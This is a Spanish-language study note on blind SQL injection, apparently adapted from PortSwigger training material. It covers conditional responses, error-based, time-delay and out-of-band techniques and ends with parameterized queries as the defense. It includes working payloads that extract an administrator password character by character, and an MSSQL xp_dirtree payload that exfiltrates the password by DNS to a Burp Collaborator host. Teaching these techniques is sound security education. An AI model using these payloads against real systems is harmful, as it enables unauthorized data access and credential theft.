---
tags:
  - ciberseguridad
  - web
  - sqli
  - blind
  - oast
  - pentesting
aliases:
  - Blind SQL Injection
  - Blind SQLi
  - SQLi ciega
---

# Inyección SQL Ciega (Blind SQLi)

> [!abstract] Resumen
> Muchos casos de inyección SQL son **ciegos**: la aplicación no devuelve ni los resultados de la consulta ni los detalles de los errores de la base de datos en sus respuestas. Siguen siendo explotables para acceder a datos no autorizados, pero con técnicas más complejas y laboriosas que las de la [[Inyección SQL|inyección SQL visible]].

## Índice

- [[#¿Qué es la inyección SQL ciega?]]
- [[#Resumen de técnicas]]
- [[#Respuestas condicionales]]
- [[#Inyección SQL basada en errores]]
- [[#Errores condicionales]]
- [[#Mensajes de error detallados]]
- [[#Retrasos de tiempo]]
- [[#Técnicas fuera de banda (OAST)]]
- [[#Prevención]]

---

## ¿Qué es la inyección SQL ciega?

Ocurre cuando una aplicación es vulnerable a inyección SQL, pero sus respuestas HTTP **no contienen** ni los resultados de la consulta ni los detalles de ningún error de la base de datos.

Muchas técnicas, como los [[Ataques UNION (SQLi)|ataques UNION]], **no funcionan** aquí, porque dependen de poder ver los resultados de la consulta inyectada en la respuesta de la aplicación. Aun así, es posible explotar la inyección ciega para acceder a datos no autorizados, usando técnicas distintas.

---

## Resumen de técnicas

Según la naturaleza de la vulnerabilidad y la base de datos implicada, se puede recurrir a:

- **Cambiar la lógica de la consulta** para provocar una diferencia detectable en la respuesta, según sea verdadera o falsa una condición. Esto puede implicar inyectar una condición en lógica booleana, o desencadenar condicionalmente un error (por ejemplo, una división por cero).
- **Provocar un retraso condicional** en el procesamiento de la consulta, para inferir la verdad de la condición según el tiempo que tarda la aplicación en responder.
- **Activar una interacción de red fuera de banda** mediante técnicas **OAST**. Es la técnica más potente, porque funciona incluso donde las demás no, y a menudo permite **exfiltrar los datos directamente** por el canal fuera de banda (por ejemplo, incluyéndolos en una consulta DNS a un dominio propio).

---

## Respuestas condicionales

**Escenario.** Una aplicación usa cookies de seguimiento para analítica. Las solicitudes incluyen una cabecera como:

```
Cookie: TrackingId=u5YD3PapBcR4lN3e7Tj4
```

Al procesar una solicitud con `TrackingId`, la aplicación ejecuta esta consulta para saber si el usuario ya es conocido:

```sql
SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'u5YD3PapBcR4lN3e7Tj4'
```

La consulta es vulnerable, pero sus resultados **no se devuelven** al usuario. Sin embargo, la aplicación se comporta distinto según si la consulta devuelve datos: si el `TrackingId` es reconocido, aparece un mensaje de "Bienvenido de nuevo".

Esa diferencia basta para explotar la vulnerabilidad, activando distintas respuestas según la condición inyectada:

| Valor de `TrackingId` | Condición inyectada | Resultado |
| --- | --- | --- |
| `…xyz' AND '1'='1` | Verdadera | La consulta devuelve resultados → aparece "Bienvenido de nuevo" |
| `…xyz' AND '1'='2` | Falsa | La consulta no devuelve resultados → no aparece el mensaje |

Esto permite determinar la respuesta a cualquier condición inyectada y **extraer datos carácter a carácter**.

**Ejemplo: extraer la contraseña del administrador.** Con una tabla `Users` (columnas `Username`, `Password`) y un usuario `Administrator`:

```sql
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm
```

→ Aparece "Bienvenido de nuevo": el primer carácter es **mayor que** `m`.

```sql
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 't
```

→ No aparece: el primer carácter **no es mayor que** `t`.

```sql
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's
```

→ Aparece: el primer carácter **es** `s`. Repitiendo el proceso se determina la contraseña completa.

> [!note] Nombre de la función
> `SUBSTRING` se llama `SUBSTR` en algunos motores de base de datos. Consulta la [cheat sheet de inyección SQL](https://portswigger.net/web-security/sql-injection/cheat-sheet)para más detalles.

---

## Inyección SQL basada en errores

Se refiere a los casos en los que se pueden usar **mensajes de error** para extraer o inferir datos confidenciales, incluso en contextos ciegos. Las posibilidades dependen de la configuración de la base de datos y del tipo de errores que se puedan provocar:

- Inducir una **respuesta de error específica** según el resultado de una expresión booleana, explotable igual que las respuestas condicionales (ver [[#Errores condicionales]]).
- Activar mensajes de error que **muestren los datos** devueltos por la consulta, lo que convierte una vulnerabilidad ciega en una visible (ver [[#Mensajes de error detallados]]).

---

## Errores condicionales

Algunas aplicaciones ejecutan consultas SQL pero su comportamiento **no cambia** según si devuelven datos, así que la técnica de respuestas condicionales no sirve. A menudo sí es posible lograr que la aplicación responda distinto según si ocurre un **error SQL**: se modifica la consulta para que falle solo si la condición es verdadera, y un error no controlado suele generar alguna diferencia en la respuesta (por ejemplo, un mensaje de error).

**Ejemplo con `TrackingId`:**

```sql
xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a
xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
```

`CASE` evalúa una condición y devuelve una expresión u otra según el resultado:

- **Primera entrada:** `CASE` se evalúa como `'a'` → **sin error**.
- **Segunda entrada:** se evalúa como `1/0` → **error de división por cero**.

Si ese error provoca una diferencia en la respuesta HTTP, sirve para inferir si la condición inyectada es verdadera. Con esto se puede extraer datos carácter a carácter:

```sql
xyz' AND (SELECT CASE WHEN (Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') THEN 1/0 ELSE 'a' END FROM Users)='a
```

> [!note] Varía según el motor
> Existen distintas formas de provocar errores condicionales, y las técnicas más eficaces varían según la base de datos. Consulta la [cheat sheet de inyección SQL](https://portswigger.net/web-security/sql-injection/cheat-sheet).

---

## Mensajes de error detallados

Una base de datos mal configurada a veces genera **mensajes de error detallados**, útiles para un atacante. Ejemplo, tras inyectar una comilla simple en un parámetro `id`:

```
Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = '''. Expected char
```

Esto revela la **consulta completa** construida con la entrada del atacante: en este caso, se inyecta dentro de una cadena entre comillas en una cláusula `WHERE`. Eso facilita construir una consulta válida con una carga maliciosa; comentar el resto de la consulta evitaría que la comilla sobrante rompiera la sintaxis.

En ocasiones es posible lograr que el mensaje de error **incluya datos** devueltos por la consulta, lo que convierte una vulnerabilidad ciega en visible. Para esto se puede usar la función `CAST()`, que convierte un tipo de dato en otro. Por ejemplo, ante una consulta que contenga:

```sql
CAST((SELECT example_column FROM example_table) AS int)
```

Si el dato que se intenta leer es una cadena, convertirlo a un tipo incompatible como `int` puede producir un error como:

```
ERROR: invalid input syntax for type integer: "Example data"
```

Esta técnica también es útil cuando un **límite de caracteres** impide activar respuestas condicionales.

---

## Retrasos de tiempo

Si la aplicación **maneja con elegancia** los errores de la base de datos, no habrá diferencia en la respuesta y la técnica de errores condicionales no funcionará. En ese caso, suele ser posible explotar la vulnerabilidad provocando **retrasos de tiempo** según si una condición es verdadera o falsa. Como las consultas suelen procesarse de forma **síncrona**, retrasar su ejecución retrasa también la respuesta HTTP, lo que permite inferir la condición por el tiempo que tarda en llegar la respuesta.

Las técnicas para provocar el retraso dependen del motor de base de datos. En **Microsoft SQL Server**:

```sql
'; IF (1=2) WAITFOR DELAY '0:0:10'--
'; IF (1=1) WAITFOR DELAY '0:0:10'--
```

- **Primera entrada:** no hay retraso, porque `1=2` es falsa.
- **Segunda entrada:** retraso de **10 segundos**, porque `1=1` es verdadera.

Para extraer datos carácter a carácter:

```sql
'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') = 1 WAITFOR DELAY '0:0:{delay}'--
```

> [!note] Varía según el motor
> Hay varias formas de provocar retrasos de tiempo en SQL, y las técnicas cambian según la base de datos. Consulta la [cheat sheet de inyección SQL](https://portswigger.net/web-security/sql-injection/cheat-sheet).

---

## Técnicas fuera de banda (OAST)

Una aplicación puede ejecutar la misma consulta vulnerable, pero de forma **asíncrona**: continúa procesando la solicitud en un hilo y usa otro hilo para ejecutar la consulta con la cookie de seguimiento. La consulta sigue siendo vulnerable, pero ninguna técnica anterior sirve, porque la respuesta no depende de los datos devueltos, de un error, ni del tiempo de ejecución.

En este caso, suele ser posible explotar la vulnerabilidad activando **interacciones de red fuera de banda** hacia un sistema propio, de forma condicional, para inferir información pieza por pieza. Más útil aún: los datos pueden **exfiltrarse directamente** dentro de esa interacción.

Se pueden usar distintos protocolos, pero el más eficaz suele ser **DNS**, porque muchas redes de producción permiten la salida libre de consultas DNS al ser esenciales para su funcionamiento normal.

> [!note] Herramienta recomendada
> La forma más fácil y fiable de usar técnicas OAST es **Burp Collaborator**, un servidor con implementaciones de varios servicios de red (incluido DNS) que permite detectar cuándo se producen interacciones como resultado de enviar cada *payload*. Burp Suite Professional incluye un cliente ya configurado para usarlo. Más información en la [documentación de Burp Collaborator](https://portswigger.net/burp/documentation/desktop/tools/collaborator).

Las técnicas para provocar una consulta DNS dependen del motor. En **Microsoft SQL Server**:

```sql
'; exec master..xp_dirtree '//0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net/a'--
```

Esto hace que la base de datos resuelva el dominio:

```
0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net
```

Con **Burp Collaborator** se genera un subdominio único y se sondea el servidor para confirmar cuándo se produce la búsqueda DNS.

**Exfiltración de datos.** Una vez confirmada la forma de activar interacciones fuera de banda, se puede usar el canal para filtrar datos:

```sql
'; declare @p varchar(1024);set @p=(SELECT password FROM users WHERE username='Administrator');exec('master..xp_dirtree "//'+@p+'.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net/a"')--
```

Esta entrada lee la contraseña de `Administrator`, la añade como subdominio de Collaborator y provoca la búsqueda DNS, que revela la contraseña capturada:

```
S3cure.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net
```

> [!warning] Por qué preferir OAST
> Las técnicas OAST tienen una alta probabilidad de éxito y permiten exfiltrar datos directamente por el canal fuera de banda. Por eso suelen preferirse **incluso cuando otras técnicas ciegas también funcionan**.

> [!note] Varía según el motor
> Hay varias formas de activar interacciones fuera de banda, y las técnicas cambian según la base de datos. Consulta la [cheat sheet de inyección SQL](https://portswigger.net/web-security/sql-injection/cheat-sheet).

---

## Prevención

Aunque las técnicas para encontrar y explotar inyección SQL ciega son más sofisticadas que las de la inyección visible, las medidas de prevención son **las mismas**: el uso cuidadoso de **consultas parametrizadas** (*prepared statements*), que garantizan que la entrada del usuario no pueda interferir con la estructura de la consulta SQL prevista.

